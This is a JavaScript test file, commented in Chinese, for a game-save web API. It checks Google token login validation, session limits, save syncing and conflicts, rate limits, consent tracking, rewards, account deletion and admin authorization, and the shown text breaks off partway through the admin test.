// API 測試：直接呼叫 worker.fetch（不經過瀏覽器），資料庫是 node:sqlite 模擬的 D1。
// 跑法：node --no-warnings tests/api.test.mjs
import assert from 'node:assert/strict';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import worker from '../src/worker.js';
import { makeEnv, fakeCredential, google } from '../devserver.mjs';

const ROOT = path.join(path.dirname(fileURLToPath(import.meta.url)), '../public');
const ORIGIN = 'http://localhost:8788';
const newEnv = (vars = {}) => makeEnv(ROOT, { SAVE_GAP_MS: '0', ...vars });

async function call(env, method, p, { body, cookie, bearer, headers = {}, raw } = {}) {
  const h = { ...headers };
  if (method === 'POST' && !('origin' in h)) h.origin = ORIGIN;
  if (method === 'POST' && !('content-type' in h)) h['content-type'] = 'application/json';
  for (const k of Object.keys(h)) if (h[k] === null) delete h[k];
  if (cookie) h.cookie = cookie;
  if (bearer) h.authorization = 'Bearer ' + bearer;
  const rq = new Request(ORIGIN + p, { method, headers: h, body: method === 'POST' ? (raw !== undefined ? raw : JSON.stringify(body || {})) : undefined });
  Object.defineProperty(rq, 'cf', { value: { country: 'TW', city: 'Taipei' } });
  const res = await worker.fetch(rq, env);
  const text = Buffer.from(await res.arrayBuffer()).toString('utf8');   // 保留 BOM
  let data = null; try { data = JSON.parse(text); } catch (e) {}
  return { status: res.status, data, text, headers: res.headers, setCookie: res.headers.get('set-cookie') || '' };
}
const cookieOf = (r) => r.setCookie.split(';')[0];
async function signIn(env, claims, extra = {}) {
  const r = await call(env, 'POST', '/api/login', { body: { credential: await fakeCredential(claims), ver: '3', ...extra } });
  assert.equal(r.status, 200, 'login ' + JSON.stringify(r.data));
  return { cookie: cookieOf(r), me: r.data, res: r };
}
const amy = { sub: '111', email: 'amy@example.com', given_name: 'Amy' };
const sql = (env, s, ...a) => env.DB.raw.prepare(s).all(...a);
const one = (env, s, ...a) => env.DB.raw.prepare(s).get(...a);
const save = (env, cookie, game, body) => call(env, 'POST', '/api/save/' + game, { cookie, body: { h: 'h', playedAt: Date.now(), ...body } });

const tests = [];
const T = (name, f) => tests.push([name, f]);

T('登入：成功、cookie 有 __Host- 前綴、HttpOnly、Secure、SameSite=Lax', async () => {
  const env = newEnv();
  const { res, me } = await signIn(env, amy);
  assert.match(res.setCookie, /^__Host-sp_session=[a-f0-9]{64}; Path=\/; Max-Age=\d+; HttpOnly; Secure; SameSite=Lax$/);
  assert.equal(me.user.email, 'amy@example.com'); assert.equal(me.user.name, 'Amy'); assert.equal(me.left, 99); assert.equal(me.cap, 100);
  assert.equal(me.admin, undefined, '回覆裡不應該有 admin 旗標');
  const u = one(env, 'SELECT * FROM users'); assert.equal(u.country, 'TW'); assert.equal(u.city, 'Taipei');
  const again = await call(env, 'GET', '/api/me', { cookie: cookieOf(res) });
  assert.equal(again.data.user.email, 'amy@example.com');
  assert.equal((await call(env, 'GET', '/api/me')).data.user, null);
});

T('登入：壞憑證全部 401，而且不寫入資料庫', async () => {
  const env = newEnv();
  const bad = [
    'a.b.c', 'not-a-token', '',
    await fakeCredential({ ...amy, aud: 'other-client' }),
    await fakeCredential({ ...amy, email_verified: false }),
    await fakeCredential({ ...amy, email_verified: 'true' }),
    await fakeCredential({ ...amy, iss: 'https://evil.example' }),
    await fakeCredential({ ...amy, exp: Math.floor(Date.now() / 1000) - 5 }),
    await fakeCredential(amy, { alg: 'none' }),
    await fakeCredential(amy, { kid: 'nobody' }),
    Buffer.from('null').toString('base64url') + '.' + Buffer.from('{}').toString('base64url') + '.AAAA',   // header 是 null（以前會 500）
  ];
  const tampered = (await fakeCredential(amy)).split('.'); tampered[1] = Buffer.from(JSON.stringify({ sub: '999', email: 'x@y.z', email_verified: true, aud: 'test-client', iss: 'accounts.google.com', exp: 9e9 })).toString('base64url');
  bad.push(tampered.join('.'));
  for (const c of bad) { const r = await call(env, 'POST', '/api/login', { body: { credential: c } }); assert.equal(r.status, 401, 'should be 401: ' + c.slice(0, 30)); }
  assert.equal(one(env, 'SELECT COUNT(*) n FROM users').n, 0); assert.equal(one(env, 'SELECT COUNT(*) n FROM sessions').n, 0); assert.equal(one(env, 'SELECT COUNT(*) n FROM login_tokens').n, 0);
  const off = newEnv({ GOOGLE_CLIENT_ID: '' });   // 沒設定用戶端 ID：登入一律失敗
  assert.equal((await call(off, 'POST', '/api/login', { body: { credential: await fakeCredential(amy) } })).status, 401);
  assert.equal((await call(off, 'GET', '/api/me')).data.clientId, '');
});

T('登入：Google 換了金鑰（沒看過的 kid）會重新抓一次公鑰', async () => {
  const env = newEnv();
  await signIn(env, amy);
  const kp = await crypto.subtle.generateKey({ name: 'RSASSA-PKCS1-v1_5', modulusLength: 2048, publicExponent: new Uint8Array([1, 0, 1]), hash: 'SHA-256' }, true, ['sign', 'verify']);
  const jwk2 = { ...(await crypto.subtle.exportKey('jwk', kp.publicKey)), kid: 'k2', alg: 'RS256' };
  const b64 = (x) => Buffer.from(x).toString('base64url');
  const h = b64(JSON.stringify({ alg: 'RS256', kid: 'k2' })), p = b64(JSON.stringify({ iss: 'accounts.google.com', aud: 'test-client', exp: Math.floor(Date.now() / 1000) + 600, email_verified: true, sub: '222', email: 'bo@example.com' }));
  const cred = h + '.' + p + '.' + b64(new Uint8Array(await crypto.subtle.sign('RSASSA-PKCS1-v1_5', kp.privateKey, new TextEncoder().encode(h + '.' + p))));
  const oldKeys = google.keys; google.keys = [...oldKeys, jwk2];
  const realNow = Date.now;
  try {
    const before = google.fetches;
    assert.equal((await call(env, 'POST', '/api/login', { body: { credential: cred } })).status, 401, '一分鐘內不重抓');
    assert.equal(google.fetches, before);
    Date.now = () => realNow() + 61 * 1000;
    assert.equal((await call(env, 'POST', '/api/login', { body: { credential: cred } })).status, 200, '超過一分鐘後遇到新 kid 會重抓');
    assert.equal(google.fetches, before + 1);
  } finally { Date.now = realNow; google.keys = oldKeys; }
});

T('登入重播：同一張憑證第二次被拒絕，不會多開登入狀態；一個帳號最多 10 個登入狀態', async () => {
  const env = newEnv();
  const cred = await fakeCredential(amy);
  assert.equal((await call(env, 'POST', '/api/login', { body: { credential: cred } })).status, 200);
  for (let i = 0; i < 20; i++) { const r = await call(env, 'POST', '/api/login', { body: { credential: cred } }); assert.equal(r.status, 401); assert.equal(r.data.error, 'replayed'); }
  assert.equal(one(env, 'SELECT COUNT(*) n FROM sessions').n, 1);
  const first = await signIn(env, amy);
  for (let i = 0; i < 13; i++) await signIn(env, amy);
  assert.equal(one(env, 'SELECT COUNT(*) n FROM sessions').n, 10);
  assert.equal((await call(env, 'GET', '/api/me', { cookie: first.cookie })).data.user, null, '最舊的登入狀態被擠掉');
  // 過期的重播紀錄會被清掉
  env.DB.raw.exec('UPDATE login_tokens SET exp = 1');
  await signIn(env, amy);
  assert.equal(one(env, 'SELECT COUNT(*) n FROM login_tokens').n, 1);
});

T('名額：99 人時 8 個人同時註冊，只會成功 1 個；滿了之後舊帳號照樣能登入', async () => {
  const env = newEnv();
  for (let i = 0; i < 99; i++) env.DB.raw.prepare("INSERT INTO users (id,email,created_at,unsub_token) VALUES (?,?,1,?)").run('old' + i, 'old' + i + '@example.com', 't' + i);
  env.DB.raw.exec("UPDATE meta SET v = 99 WHERE k = 'users'");
  const creds = await Promise.all([...Array(8)].map((_, i) => fakeCredential({ sub: 'new' + i, email: 'new' + i + '@example.com' })));
  const rs = await Promise.all(creds.map((c) => call(env, 'POST', '/api/login', { body: { credential: c } })));
  assert.equal(rs.filter((r) => r.status === 200).length, 1);
  assert.equal(rs.filter((r) => r.status === 403 && r.data.error === 'full').length, 7);
  assert.equal(one(env, 'SELECT COUNT(*) n FROM users').n, 100); assert.equal(one(env, "SELECT v FROM meta WHERE k='users'").v, 100);
  assert.equal((await call(env, 'GET', '/api/me')).data.left, 0);
  assert.equal((await call(env, 'POST', '/api/login', { body: { credential: await fakeCredential({ sub: 'old5', email: 'old5@example.com' }) } })).status, 200);
  assert.equal(one(env, "SELECT v FROM meta WHERE k='users'").v, 100);
  // 名額由 USER_CAP 決定
  const small = newEnv({ USER_CAP: '2' });
  await signIn(small, { sub: 'a', email: 'a@example.com' }); await signIn(small, { sub: 'b', email: 'b@example.com' });
  assert.equal((await call(small, 'POST', '/api/login', { body: { credential: await fakeCredential({ sub: 'c', email: 'c@example.com' }) } })).data.error, 'full');
});

T('每次開頁面只有一次查詢，而且沒有任何列出清單的動作', async () => {
  const env = newEnv();
  const { cookie } = await signIn(env, amy);
  await save(env, cookie, 'duvet', { base: 0, data: { total: 5 } });
  await call(env, 'GET', '/api/me?game=duvet');   // 先讓 games.json 進快取
  const seen = []; const prep = env.DB.prepare; env.DB.prepare = (s) => { seen.push(s); return prep(s); };
  await call(env, 'GET', '/api/me?game=duvet'); assert.equal(seen.length, 1, '未登入：1 次查詢'); assert.match(seen[0], /FROM meta/);
  seen.length = 0; const r = await call(env, 'GET', '/api/me?game=duvet&have=-1', { cookie }); assert.equal(seen.length, 1, '已登入：1 次查詢'); assert.equal(r.data.save.data.total, 5);
  seen.length = 0; await call(env, 'GET', '/api/status'); assert.equal(seen.length, 1); assert.doesNotMatch(seen[0], /FROM users/);
  env.DB.prepare = prep;
});

T('兩台裝置用 rev 同步：A 存、B 讀到、B 存、A 用舊 rev 存會拿到 409 和目前那份', async () => {
  const env = newEnv();
  const A = await signIn(env, amy), B = await signIn(env, amy);
  let r = await save(env, A.cookie, 'duvet', { base: 0, h: 'h1', data: { total: 10 }, score: 10 });
  assert.equal(r.status, 200); assert.equal(r.data.rev, 1);
  r = await call(env, 'GET', '/api/me?game=duvet&have=-1', { cookie: B.cookie });
  assert.deepEqual(r.data.save.data, { total: 10 }); assert.equal(r.data.save.rev, 1); assert.equal(r.data.save.h, 'h1');
  r = await call(env, 'GET', '/api/me?game=duvet&have=1', { cookie: B.cookie }); assert.equal(r.data.save.rev, 1); assert.equal(r.data.save.data, undefined, 'have 相同就不傳內容');
  r = await save(env, B.cookie, 'duvet', { base: 1, h: 'h2', data: { total: 25 } }); assert.equal(r.data.rev, 2);
  r = await save(env, A.cookie, 'duvet', { base: 1, h: 'h3', data: { total: 11 } });
  assert.equal(r.status, 409); assert.equal(r.data.error, 'conflict'); assert.equal(r.data.save.rev, 2); assert.deepEqual(r.data.save.data, { total: 25 });
  assert.equal(JSON.parse(one(env, 'SELECT data FROM saves').data).total, 25, '舊分頁沒有蓋掉新進度');
  r = await save(env, A.cookie, 'duvet', { base: 0, data: { total: 1 } }); assert.equal(r.status, 409, 'base 0 但雲端已有 → 409');
  r = await call(env, 'GET', '/api/save/duvet?have=2', { cookie: A.cookie }); assert.equal(r.data.same, true);
  r = await call(env, 'GET', '/api/save/duvet?have=1', { cookie: A.cookie }); assert.equal(r.data.save.rev, 2);
  r = await save(env, A.cookie, 'duvet', { base: 2, data: { total: 30 } }); assert.equal(r.data.rev, 3);
  // 兩台同時送第一份：只有一台成功，另一台 409
  const C = await signIn(env, { sub: '333', email: 'c@example.com' }), D = await signIn(env, { sub: '333', email: 'c@example.com' });
  const both = await Promise.all([save(env, C.cookie, 'duvet', { base: 0, data: { a: 1 } }), save(env, D.cookie, 'duvet', { base: 0, data: { a: 2 } })]);
  assert.deepEqual(both.map((x) => x.status).sort(), [200, 409]);
  // 兩個遊戲互不影響
  await save(env, A.cookie, 'duvet-coin', { base: 0, data: { coins: 3 } });
  assert.equal(JSON.parse(one(env, "SELECT data FROM saves WHERE user_id='111' AND game='duvet'").data).total, 30);
  r = await call(env, 'GET', '/api/me', { cookie: A.cookie }); assert.deepEqual(Object.keys(r.data.games).sort(), ['duvet', 'duvet-coin']); assert.equal(r.data.save, null);
});

T('強制覆蓋會留下上一份，可以還原；重置（keep）也會留', async () => {
  const env = newEnv();
  const { cookie } = await signIn(env, amy);
  await save(env, cookie, 'duvet', { base: 0, data: { total: 100 } });
  let r = await save(env, cookie, 'duvet', { base: 0, force: true, data: { total: 3 } }); assert.equal(r.data.rev, 2);
  assert.equal(JSON.parse(one(env, 'SELECT prev_data FROM saves').prev_data).total, 100);
  r = await call(env, 'GET', '/api/me?game=duvet', { cookie }); assert.equal(r.data.save.hasPrev, true);
  r = await call(env, 'POST', '/api/save/duvet/restore', { cookie }); assert.equal(r.data.save.rev, 3); assert.equal(r.data.save.data.total, 100);
  assert.equal(JSON.parse(one(env, 'SELECT prev_data FROM saves').prev_data).total, 3);
  r = await save(env, cookie, 'duvet', { base: 3, keep: true, data: { total: 0 } }); assert.equal(r.data.rev, 4);
  assert.equal(JSON.parse(one(env, 'SELECT prev_data FROM saves').prev_data).total, 100);
  r = await save(env, cookie, 'duvet', { base: 4, data: { total: 1 } });
  assert.equal(JSON.parse(one(env, 'SELECT prev_data FROM saves').prev_data).total, 100, '一般存檔不動上一份');
  assert.equal((await call(env, 'POST', '/api/save/duvet-coin/restore', { cookie })).status, 404);
  r = await save(env, cookie, 'duvet-coin', { base: 0, force: true, data: { x: 1 } }); assert.equal(r.data.rev, 1, '雲端沒有東西時 force 等於第一份');
});

T('存檔限制：未知 slug、太大（以位元組計）、格式不對、未登入', async () => {
  const env = newEnv();
  const { cookie } = await signIn(env, amy);
  assert.equal((await save(env, cookie, 'not-a-game', { base: 0, data: { a: 1 } })).data.error, 'bad_game');
  assert.equal((await save(env, cookie, 'constructor', { base: 0, data: { a: 1 } })).data.error, 'bad_game');
  assert.equal((await call(env, 'GET', '/api/me?game=not-a-game', { cookie })).data.gameUnknown, true);
  assert.equal(one(env, 'SELECT COUNT(*) n FROM saves').n, 0);
  assert.equal((await save(env, cookie, 'duvet', { base: 0, data: { s: '棉'.repeat(11000) } })).status, 413, '33 KB 的中文（字數只有 11000）');
  assert.equal((await save(env, cookie, 'duvet', { base: 0, data: { s: 'x'.repeat(40000) } })).status, 413);
  assert.equal((await save(env, cookie, 'duvet', { base: 0, data: { s: 'x'.repeat(30000) } })).status, 200);
  assert.equal((await save(env, cookie, 'duvet-coin', { base: 0, data: [1, 2] })).data.error, 'bad_data');
  assert.equal((await call(env, 'POST', '/api/save/duvet', { cookie, raw: '{oops' })).data.error, 'bad_json');
  assert.equal((await save(env, null, 'duvet', { base: 0, data: { a: 1 } })).status, 401);
  assert.equal((await call(env, 'GET', '/api/save/duvet')).status, 401);
});

T('寫入節流：同一遊戲 5 秒內第二次寫入 429；每日上限 429；別的遊戲不受影響', async () => {
  const env = newEnv({ SAVE_GAP_MS: undefined });   // 用預設的 5 秒
  const { cookie } = await signIn(env, amy);
  assert.equal((await save(env, cookie, 'duvet', { base: 0, data: { n: 1 } })).status, 200);
  let r = await save(env, cookie, 'duvet', { base: 1, data: { n: 2 } });
  assert.equal(r.status, 429); assert.equal(r.data.error, 'too_soon'); assert.ok(r.data.retryAfter >= 1 && r.data.retryAfter <= 5);
  assert.equal((await save(env, cookie, 'duvet-coin', { base: 0, data: { n: 1 } })).status, 200);
  let ok = 0; for (let i = 0; i < 30; i++) if ((await save(env, cookie, 'duvet', { base: 1, data: { n: i } })).status === 200) ok++;
  assert.equal(ok, 0, '連打 30 次一次都不會寫入'); assert.equal(one(env, "SELECT rev FROM saves WHERE game='duvet'").rev, 1);
  env.DB.raw.exec("UPDATE saves SET updated_at = updated_at - 6000 WHERE game='duvet'");
  assert.equal((await save(env, cookie, 'duvet', { base: 1, data: { n: 3 } })).status, 200);
  env.DB.raw.exec("UPDATE saves SET updated_at = updated_at - 6000, day_n = 1000 WHERE game='duvet'");
  r = await save(env, cookie, 'duvet', { base: 2, data: { n: 4 } }); assert.equal(r.status, 429); assert.equal(r.data.error, 'daily_limit');
  r = await save(env, cookie, 'duvet', { base: 2, force: true, data: { n: 4 } }); assert.equal(r.status, 429, 'force 也受每日上限限制');
  env.DB.raw.exec("UPDATE saves SET day = day - 1 WHERE game='duvet'");
  assert.equal((await save(env, cookie, 'duvet', { base: 2, data: { n: 5 } })).status, 200, '隔天歸零');
  assert.equal(one(env, "SELECT day_n FROM saves WHERE game='duvet'").day_n, 1);
});

T('跨站請求：Origin 不對、沒有 Origin、型別不對都被拒絕；沒有會改資料的 GET', async () => {
  const env = newEnv();
  const { cookie } = await signIn(env, amy);
  assert.equal((await call(env, 'POST', '/api/logout', { cookie, headers: { origin: 'https://evil.example' } })).status, 403);
  assert.equal((await call(env, 'POST', '/api/logout', { cookie, headers: { origin: 'https://lend.suising.com' } })).status, 403);
  assert.equal((await call(env, 'POST', '/api/logout', { cookie, headers: { origin: 'null' } })).status, 403);
  assert.equal((await call(env, 'POST', '/api/logout', { cookie, headers: { origin: null } })).status, 403, '沒有 Origin 也沒有 Sec-Fetch-Site');
  assert.equal((await call(env, 'POST', '/api/logout', { cookie, headers: { origin: null, 'sec-fetch-site': 'same-origin' } })).status, 200);
  const again = await signIn(env, amy);
  assert.equal((await call(env, 'POST', '/api/delete', { cookie: again.cookie, headers: { 'sec-fetch-site': 'cross-site' } })).status, 403);
  assert.equal((await call(env, 'POST', '/api/delete', { cookie: again.cookie, headers: { 'content-type': 'text/plain' } })).status, 415);
  assert.equal((await call(env, 'GET', '/api/delete', { cookie: again.cookie })).status, 404);
  assert.equal((await call(env, 'GET', '/api/logout', { cookie: again.cookie })).status, 404);
  assert.equal(one(env, 'SELECT COUNT(*) n FROM users').n, 1);
  const rq = new Request(ORIGIN + '/api/me', { method: 'PUT' }); assert.equal((await worker.fetch(rq, env)).status, 405);
});

T('行銷狀態三態：轉換規則、每次改動都留紀錄、版本有存', async () => {
  const env = newEnv();
  const st = () => one(env, "SELECT marketing, marketing_ver, marketing_at FROM users WHERE id='111'");
  const log = () => sql(env, "SELECT action, wording_ver, source FROM consent_log WHERE user_id='111' ORDER BY id").map((r) => r.action + '/' + r.wording_ver + '/' + r.source);
  let s = await signIn(env, amy);                                   // 沒勾 → notice
  assert.equal(s.me.user.marketing, 'notice'); assert.equal(st().marketing_ver, '3'); assert.ok(st().marketing_at > 0);
  assert.deepEqual(log(), ['notice/3/login_sheet']);
  s = await signIn(env, amy, { marketing: true });                  // 之後登入有勾 → explicit
  assert.equal(s.me.user.marketing, 'explicit'); assert.deepEqual(log(), ['notice/3/login_sheet', 'grant/3/login_sheet']);
  s = await signIn(env, amy);                                       // 之後登入沒勾 → 不降級
  assert.equal(st().marketing, 'explicit'); assert.equal(log().length, 2);
  let r = await call(env, 'POST', '/api/marketing', { cookie: s.cookie, body: { state: 'off', ver: '3' } });
  assert.equal(r.data.marketing, 'off'); assert.deepEqual(log().slice(-1), ['withdraw/3/account_panel']);
  r = await call(env, 'POST', '/api/marketing', { cookie: s.cookie, body: { state: 'off', ver: '3' } }); assert.equal(log().length, 3, '狀態沒變不重複記');
  s = await signIn(env, amy);                                       // off 之後再登入（沒勾）→ 還是 off
  assert.equal(s.me.user.marketing, 'off'); assert.equal(st().marketing, 'off'); assert.equal(log().length, 3);
  r = await call(env, 'POST', '/api/marketing', { cookie: s.cookie, body: { state: 'explicit', ver: '3' } });   // 面板打開 → explicit
  assert.equal(r.data.marketing, 'explicit'); assert.equal(log().length, 4);
  await call(env, 'POST', '/api/marketing', { cookie: s.cookie, body: { state: 'off', ver: '3' } });
  s = await signIn(env, amy, { marketing: true });                  // off 之後登入有勾 → explicit
  assert.equal(st().marketing, 'explicit'); assert.equal(log().length, 6);
  for (const bad of ['notice', true, 1, undefined]) assert.equal((await call(env, 'POST', '/api/marketing', { cookie: s.cookie, body: { state: bad } })).status, 400, '不能由請求設成 ' + bad);
  // 新帳號有勾 → 一開始就是 explicit
  const b = await signIn(env, { sub: '222', email: 'bo@example.com' }, { marketing: true });
  assert.equal(b.me.user.marketing, 'explicit');
  assert.deepEqual(sql(env, "SELECT action, wording_ver FROM consent_log WHERE user_id='222'").map((x) => x.action + x.wording_ver), ['grant3']);
});

T('取消同意不會被同時進行的存檔或登入蓋掉', async () => {
  const env = newEnv();
  const A = await signIn(env, amy, { marketing: true }), B = await signIn(env, amy);
  await save(env, A.cookie, 'duvet', { base: 0, data: { n: 0 } });
  for (let round = 0; round < 25; round++) {
    env.DB.raw.exec("UPDATE users SET marketing = 'explicit'");
    const jobs = [];
    for (let i = 0; i < 4; i++) jobs.push(save(env, i % 2 ? A.cookie : B.cookie, i % 2 ? 'duvet' : 'duvet-coin', { base: round, force: i > 1, data: { n: round, i } }));
    jobs.splice(round % 5, 0, call(env, 'POST', '/api/marketing', { cookie: A.cookie, body: { state: 'off', ver: '3' } }));
    if (round < 6) jobs.push(call(env, 'POST', '/api/login', { body: { credential: await fakeCredential(amy) } }));   // 另一台裝置剛好登入（沒勾）；只做幾輪，免得超過 10 個登入狀態把 A 擠掉
    jobs.push(call(env, 'GET', '/api/me?game=duvet', { cookie: B.cookie }));
    const rs = await Promise.all(jobs);
    assert.equal(rs[round % 5].data.marketing, 'off');
    assert.equal(one(env, 'SELECT marketing FROM users').marketing, 'off', 'round ' + round);
  }
  assert.equal(one(env, "SELECT COUNT(*) n FROM consent_log WHERE action='withdraw'").n, 25);
});

T('取消訂閱連結：GET 只顯示確認頁，POST 才會改成 off 並留紀錄', async () => {
  const env = newEnv();
  await signIn(env, amy, { marketing: true });
  const t = one(env, 'SELECT unsub_token FROM users').unsub_token; assert.match(t, /^[a-f0-9]{32}$/);
  let r = await call(env, 'GET', '/api/unsub?t=' + t);
  assert.equal(r.status, 200); assert.match(r.text, /確定取消/); assert.match(r.headers.get('content-security-policy'), /default-src 'none'/);
  assert.equal(one(env, 'SELECT marketing FROM users').marketing, 'explicit', 'GET 不會改狀態（信箱掃描器點連結不會誤取消）');
  r = await call(env, 'POST', '/api/unsub?t=' + t, { headers: { origin: null, 'content-type': 'application/x-www-form-urlencoded' }, raw: 'List-Unsubscribe=One-Click' });
  assert.equal(r.status, 200); assert.match(r.text, /已經取消/);
  assert.equal(one(env, 'SELECT marketing FROM users').marketing, 'off');
  assert.deepEqual({ ...one(env, 'SELECT action, source FROM consent_log ORDER BY id DESC LIMIT 1') }, { action: 'unsubscribe_link', source: 'email_link' });
  assert.match((await call(env, 'GET', '/api/unsub?t=zzz')).text, /連結不完整/);
  assert.equal((await call(env, 'POST', '/api/unsub?t=' + 'a'.repeat(32), { raw: '' })).status, 200);
});

T('禮物：只有明確同意才領得到；一個帳號一個遊戲一次，換裝置也一樣；取消同意不收回', async () => {
  const env = newEnv();
  const A = await signIn(env, amy);                                   // notice
  let r = await call(env, 'POST', '/api/reward/duvet', { cookie: A.cookie });
  assert.equal(r.status, 403); assert.equal(r.data.ok, false); assert.equal(r.data.error, 'no_consent');
  await call(env, 'POST', '/api/marketing', { cookie: A.cookie, body: { state: 'off', ver: '3' } });
  assert.equal((await call(env, 'POST', '/api/reward/duvet', { cookie: A.cookie })).data.error, 'no_consent');
  await call(env, 'POST', '/api/marketing', { cookie: A.cookie, body: { state: 'explicit', ver: '3' } });
  r = await call(env, 'POST', '/api/reward/duvet', { cookie: A.cookie }); assert.deepEqual(r.data, { ok: true, reward: 'duvet' });
  r = await call(env, 'POST', '/api/reward/duvet', { cookie: A.cookie }); assert.equal(r.data.ok, false); assert.equal(r.data.error, 'already_claimed');
  const B = await signIn(env, amy);                                   // 另一台裝置、另一個登入狀態
  assert.equal(B.me.rewarded, undefined); assert.equal((await call(env, 'GET', '/api/me?game=duvet', { cookie: B.cookie })).data.rewarded, true);
  assert.equal((await call(env, 'POST', '/api/reward/duvet', { cookie: B.cookie })).data.error, 'already_claimed');
  const race = await Promise.all([1, 2, 3, 4].map((i) => call(env, 'POST', '/api/reward/duvet-coin', { cookie: i % 2 ? A.cookie : B.cookie })));
  assert.equal(race.filter((x) => x.data.ok).length, 1, '同時領只會成功一次');
  await call(env, 'POST', '/api/marketing', { cookie: A.cookie, body: { state: 'off', ver: '3' } });
  assert.equal(one(env, 'SELECT COUNT(*) n FROM rewards').n, 2, '取消同意不收回');
  assert.equal((await call(env, 'POST', '/api/reward/d-war', { cookie: A.cookie })).data.error, 'no_consent');
  assert.equal((await call(env, 'POST', '/api/reward/nope', { cookie: A.cookie })).data.error, 'bad_game');
  assert.equal((await call(env, 'POST', '/api/reward/duvet')).status, 401);
});

T('刪除帳號：存檔、所有裝置的登入狀態、禮物、同意紀錄全部清掉；重新註冊後舊 cookie 仍然無效', async () => {
  const env = newEnv();
  const phone = await signIn(env, amy, { marketing: true }), laptop = await signIn(env, amy);
  const other = await signIn(env, { sub: '222', email: 'bo@example.com' });
  await save(env, phone.cookie, 'duvet', { base: 0, data: { a: 1 } }); await save(env, phone.cookie, 'duvet-coin', { base: 0, data: { a: 1 } });
  await save(env, other.cookie, 'duvet', { base: 0, data: { b: 1 } });
  await call(env, 'POST', '/api/reward/duvet', { cookie: phone.cookie });
  const r = await call(env, 'POST', '/api/delete', { cookie: phone.cookie });
  assert.equal(r.status, 200); assert.match(r.setCookie, /Max-Age=0/);
  for (const t of ['users', 'saves', 'sessions', 'rewards', 'consent_log']) {
    const col = t === 'users' ? 'id' : 'user_id';
    assert.equal(one(env, 'SELECT COUNT(*) n FROM ' + t + ' WHERE ' + col + " = '111'").n, 0, t + ' 還有殘留');
  }
  assert.equal(one(env, "SELECT COUNT(*) n FROM consent_log WHERE email LIKE '%amy%'").n, 0);
  assert.deepEqual({ ...one(env, "SELECT user_id, email, action FROM consent_log WHERE action='account_deleted'") }, { user_id: '', email: '', action: 'account_deleted' });
  assert.equal(one(env, "SELECT v FROM meta WHERE k='users'").v, 1);
  assert.equal(one(env, "SELECT COUNT(*) n FROM saves WHERE user_id='222'").n, 1, '別人的資料不受影響');
  assert.equal((await call(env, 'GET', '/api/me', { cookie: laptop.cookie })).data.user, null);
  const back = await signIn(env, amy);
  assert.equal((await call(env, 'GET', '/api/me', { cookie: laptop.cookie })).data.user, null, '舊 cookie 沒有復活');
  assert.equal((await call(env, 'GET', '/api/me', { cookie: phone.cookie })).data.user, null);
  assert.equal((await call(env, 'GET', '/api/me?game=duvet', { cookie: back.cookie })).data.save, null);
  assert.equal(one(env, "SELECT v FROM meta WHERE k='users'").v, 2);
});

T('登出只登出這一台；下載自己的資料', async () => {
  const env = newEnv();
  const A = await signIn(env, amy), B = await signIn(env, amy);
  await save(env, A.cookie, 'duvet', { base: 0, data: { total: 7 } });
  const ex = await call(env, 'GET', '/api/me/export', { cookie: A.cookie });
  assert.equal(ex.data.account.email, 'amy@example.com'); assert.equal(ex.data.saves[0].data.total, 7); assert.equal(ex.data.marketingLog.length, 1);
  assert.equal(ex.data.account.unsub_token, undefined); assert.equal(ex.data.account.id, undefined);
  assert.equal((await call(env, 'GET', '/api/me/export')).status, 401);
  await call(env, 'POST', '/api/logout', { cookie: A.cookie });
  assert.equal((await call(env, 'GET', '/api/me', { cookie: A.cookie })).data.user, null);
  assert.equal((await call(env, 'GET', '/api/me', { cookie: B.cookie })).data.user.email, 'amy@example.com');
});

T('管理：只有 cookie 一律 401（就算是管理者的 cookie）；非管理者的 token 403；管理者的 token 才行', async () => {
  const env = newEnv();
  const boss = { sub: '999', email: 'boss@example.com', given_name: '老闆' };
  const player = await signIn(env, amy), bossSession = await signIn(env, boss);
  for (const p of ['/api/admin/users', '/api/admin/export?list=explicit', '/api/admin/export?list=all', '/api/admin/anything']) {
    assert.equal((await call(env, 'GET', p)).status, 401, p + ' 未登入');
    assert.equal((await call(env, 'GET', p, { cookie: player.cookie })).status, 401, p + ' 玩家 cookie');
    assert.equal((await call(env, 'GET', p, { cookie: bossSession.cookie })).status, 401, p + ' 管理者的 cookie 也不行');
    assert.equal((await call(env, 'GET', p, { bearer: await fakeCredential(amy) })).status, 403, p + ' 非管理者 token');
    assert.equal((await call(env, 'GET', p, { cookie: bossSession.cookie, bearer: await fakeCredential(amy) })).status, 403);
    assert.equal((await call(env, 'GET', p, { bearer: await fakeCredential({ ...boss, aud: 'other' }) })).status, 401, p + ' 別的用戶端的 token');
    assert.equal((await call(env, 'GET', p, { bearer: await fakeCredential({ ...boss, exp: 1 }) })).status, 401, p + ' 過期 token');
    assert.equal((await call(env, 'GET', p, { bearer: 'a.b.c' })).status, 401);
  }
  assert.equal((await call(env, 'POST', '/api/admin/remove', { cookie: bossSession.cookie, body: { id: '111' } })).status, 401);
  assert.equal((await call(env, 'POST', '/api/admin/remove', { bearer: await fakeCredential(amy), body: { id: '999' } })).status, 403);
  assert.equal(one(env, 'SELECT COUNT(*) n FROM users').n, 2);
  assert.equal((await call(env, 'GET', '/api/me', { cookie: bossSession.cookie })).data.admin, undefined);
  const tok = await fakeCredential(boss);
  const r = await call(env, 'GET', '/api/admin/users', { bearer: tok });
  assert.equal(r.status, 200); assert.equal(r.data.users.length, 2); assert.deepEqual(r.data.games.map((g) => g.slug), JSON.parse((await import('node:fs')).readFileSync(new URL('../public/games.json', import.meta.url), 'utf8')).map((g) => g.slug));
  assert.equal((await call(env, 'GET', '/api/admin/users', { bearer: tok })).status, 200, '同一張 token 在有效期內可以重複用於管理頁');
  assert.equal(JSON.stringify(r.data).includes('unsub'), false);
  // 信箱大小寫、多個管理者
  const env2 = newEnv({ ADMIN_EMAILS: ' Boss@Example.com , second@example.com ' });
  assert.equal((await call(env2, 'GET', '/api/admin/users', { bearer: await fakeCredential(boss) })).status, 200);
  assert.equal((await call(env2, 'GET', '/api/admin/users', { bearer: await fakeCredential({ sub: '5', email: 'second@example.com' }) })).status, 200);
  const env3 = newEnv({ ADMIN_EMAILS: '' });
  assert.equal((await call(env3, 'GET', '/api/admin/users', { bearer: await fakeCredential(boss) })).status, 403);
  // 移除帳號
  await save(env, player.cookie, 'duvet', { base: 0, data: { a: 1 }, score: 42 });
  const rm = await call(env, 'POST', '/api/admin/remove', { bearer: tok, body: { id: '111' } });
  assert.equal(rm.data.removed, true); assert.equal(one(env, 'SELECT COUNT(*) n FROM users').n, 1); assert.equal(one(env, 'SELECT COUNT(*) n FROM saves').n, 0);
